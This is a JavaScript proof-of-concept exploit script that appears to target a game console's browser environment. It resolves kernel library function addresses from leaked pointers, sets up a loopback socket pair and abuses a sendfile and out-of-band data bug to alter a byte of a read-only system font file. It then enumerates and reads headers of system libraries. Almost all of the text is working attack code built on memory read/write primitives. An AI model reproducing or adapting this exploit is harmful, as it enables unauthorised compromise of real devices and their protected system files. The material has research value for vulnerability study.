// 1) Minimal one-byte shift: sendfile N=0x12ffe so the wrapped urp lands at
//    file offset 0x2ffe (second-to-last byte of page 0x2000). Only that byte
//    should change, to the value of 0x2fff.
// 2) Identify the app's libSceNKWebKit.sprx / libSceAgc.sprx by size + ELF hdr.
const SF_N = 0x12ffe; // sbytes & 0xffff = 0x2ffe

function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };

  const before = malloc(0x1000), after = malloc(0x1000);
  const dbuf0 = malloc(0x1000), dbuf1 = malloc(0x1000);
  const hdrNK = malloc(0x40), hdrAgc = malloc(0x40);
  const drain = malloc(0x4000);
  const saBind = malloc(16);
  write8(saBind + 0, 16); write8(saBind + 1, 2); write8(saBind + 2, 0); write8(saBind + 3, 0);
  write32(saBind + 4, 0x0100007f);
  const saOut = malloc(16); for (let i = 0; i < 16; i++) write8(saOut + i, 0);
  const salen = malloc(4); write32(salen, 16);
  const oob = malloc(1); write8(oob, 0x41);
  const sbytes = malloc(8); write32(sbytes, 0); write32(sbytes + 4, 0);
  const sndbuf = malloc(4); write32(sndbuf, SF_N + 0x10000);
  const rcvbuf = malloc(4); write32(rcvbuf, 0x10000);

  const socket = S(0x1bb10), bind = S(0x1d210), listen = S(0x1b710), getsockname = S(0x1d3f0);
  const connect = S(0x1cbe0), accept = S(0x1b430), close = S(0x1c500);
  const setsockopt = S(0x1c420), open = S(0x1bed0), read = S(0x1b8d0), lseek = S(0x1cf50);
  const sendto = S(0x1d970), sendfile = S(0x1da50), recvfrom = S(0x1cd70), getdents = S(0x1d550);

  const windows = (tag, addr) => {
    const out = [];
    for (let i = 0; i < 12; i++) out.push({ tag: tag + '_' + i, addr: addr + i * 64, length: 64 });
    return out;
  };

  globalThis.PROBE_OUTPUTS = [
    { tag: 'b_2fc0', addr: before + 0xfc0, length: 64 },
    { tag: 'a_2fc0', addr: after + 0xfc0, length: 64 },
    { tag: 'hdrNK', addr: hdrNK, length: 64 },
    { tag: 'hdrAgc', addr: hdrAgc, length: 64 },
    ...windows('lib0', dbuf0),
    ...windows('lib1', dbuf1),
    { tag: 'sbytes', addr: sbytes, length: 8 },
  ];

  const calls = [
    { address: socket, args: [2, 1, 0], tag: 'socket_srv' },
    { address: bind, args: [5, saBind, 16], tag: 'bind0' },
    { address: listen, args: [5, 1], tag: 'listen' },
    { address: getsockname, args: [5, saOut, salen], tag: 'getsockname' },
    { address: socket, args: [2, 1, 0], tag: 'socket_cli' },
    { address: connect, args: [8, saOut, 16], tag: 'connect' },
    { address: accept, args: [5, 0, 0], tag: 'accept' },
    { address: open, args: [str('/RY4BD8rpuW/common/font/SST-Roman.otf'), 0, 0], tag: 'f_font' },
    { address: setsockopt, args: [8, 0xffff, 0x1001, sndbuf, 4], tag: 'sndbuf' },
    { address: setsockopt, args: [9, 0xffff, 0x1002, rcvbuf, 4], tag: 'rcvbuf' },
    { address: lseek, args: [10, 0x2000, 0], tag: 'l_before' },
    { address: read, args: [10, before, 0x1000], tag: 'before' },
    { address: sendfile, args: [10, 8, 0, SF_N, 0, sbytes], stack_args: [0], tag: 'sendfile' },
    { address: sendto, args: [8, oob, 1, 1, 0, 0], tag: 'send_oob' },
    { address: close, args: [8], tag: 'close_cli' },
  ];
  for (let i = 0; i < 6; i++)
    calls.push({ address: recvfrom, args: [9, drain, 0x4000, 0, 0, 0], tag: 'drain' + i });
  calls.push(
    { address: lseek, args: [10, 0x2000, 0], tag: 'l_after' },
    { address: read, args: [10, after, 0x1000], tag: 'after' },
    // fd 8 was freed by close_cli; lib dir lands on 8.
    { address: open, args: [str('/RY4BD8rpuW/common/lib'), 0, 0], tag: 'o_libdir' },
    { address: getdents, args: [8, dbuf0, 0x1000], tag: 'gd_lib0' },
    { address: getdents, args: [8, dbuf1, 0x1000], tag: 'gd_lib1' },
    // first successful NK open gets fd 11 (9=conn, 10=font, 11 free)
    { address: open, args: [str('/RY4BD8rpuW/common/lib/libSceNKWebKit.sprx'), 0, 0], tag: 'o_nk' },
    { address: open, args: [str('/RY4BD8rpuW/common/lib/libSceNKWebKit.prx'), 0, 0], tag: 'o_nkprx' },
    { address: lseek, args: [11, 0, 2], tag: 'nk_size' },
    { address: lseek, args: [11, 0, 0], tag: 'nk_seek' },
    { address: read, args: [11, hdrNK, 0x40], tag: 'nk_hdr' },
    { address: open, args: [str('/RY4BD8rpuW/common/lib/libSceAgc.sprx'), 0, 0], tag: 'o_agc' },
    { address: lseek, args: [12, 0, 2], tag: 'agc_size' },
    { address: lseek, args: [12, 0, 0], tag: 'agc_seek' },
    { address: read, args: [12, hdrAgc, 0x40], tag: 'agc_hdr' },
  );
  return calls;
}
